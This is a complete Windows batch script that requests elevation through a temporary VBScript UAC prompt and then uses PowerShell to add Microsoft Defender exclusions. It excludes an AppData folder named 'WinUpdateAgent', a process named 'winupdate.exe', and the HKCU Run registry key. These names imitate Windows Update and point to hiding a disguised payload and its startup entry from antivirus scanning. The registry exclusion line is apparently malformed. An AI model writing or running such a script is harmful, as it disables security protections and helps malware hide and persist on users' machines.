@echo off
:: Request administrative privileges
>nul 2>&1 "%SYSTEMROOT%\system32\cacls.exe" "%SYSTEMROOT%\system32\config\system"
if '%errorlevel%' NEQ '0' (
    echo Requesting administrative privileges...
    goto UACPrompt
) else ( goto gotAdmin )

:UACPrompt
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
    echo UAC.ShellExecute "%~s0", "", "", "runas", 1 >> "%temp%\getadmin.vbs"
    "%temp%\getadmin.vbs"
    exit /B

:gotAdmin
    if exist "%temp%\getadmin.vbs" ( del "%temp%\getadmin.vbs" )
    pushd "%CD%"
    CD /D "%~dp0"

:: Add Exclusions via PowerShell
echo Adding folder exclusion...
powershell -Command "Add-MpPreference -ExclusionPath '$env:APPDATA\WinUpdateAgent'"

echo Adding process exclusion...
powershell -Command "Add-MpPreference -ExclusionProcess 'winupdate.exe'"

echo Adding registry exclusion...
powershell -Command "Add-MpPreference -ExclusionPath 'HKCU\Software\Microsoft\Windows\CurrentVersion\Run'"

echo.
echo Windows Security exclusions added successfully.
pause
